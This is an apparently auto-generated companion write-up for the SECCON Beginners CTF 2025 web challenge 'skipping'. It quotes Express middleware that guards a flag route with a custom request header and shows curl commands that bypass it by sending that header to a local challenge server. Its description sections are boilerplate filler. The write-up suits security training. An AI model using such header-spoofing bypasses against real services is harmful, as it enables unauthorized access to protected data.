# skipping

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D13443165EC59E54`
> Repository: SECCON/SECCON_Beginners_CTF_2025
> Original path: web/skipping/writeup.md
> Source: https://github.com/SECCON/SECCON_Beginners_CTF_2025/blob/4634eb65935a085def1c88abab2c67752d5fe822/web/skipping/writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** SECCON Beginners CTF 2025
**Difficulty:** 

## Description

Public seccon beginners ctf 2025 write-up for skipping.

## Concept

Public seccon beginners ctf 2025 write-up for skipping.

## Objective

Reproduce the documented solution for skipping and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

curl

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```js
const check = (req, res, next) => {
    if (!req.headers['x-ctf4b-request'] || req.headers['x-ctf4b-request'] !== 'ctf4b') {
        return res.status(403).send('403 Forbidden');
    }

    next();
}

app.get("/flag", check, (req, res, next) => {
    return res.send(FLAG);
})
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
curl localhost:33455/flag
403 Forbidden

curl -H "x-ctf4b-request:ctf4b" localhost:33455/flag
<REDACTED_FLAG>
```

## Source

- Repository: `SECCON/SECCON_Beginners_CTF_2025`
- Path: `web/skipping/writeup.md`
- Commit: `4634eb65935a085def1c88abab2c67752d5fe822`
- URL: https://github.com/SECCON/SECCON_Beginners_CTF_2025/blob/4634eb65935a085def1c88abab2c67752d5fe822/web/skipping/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
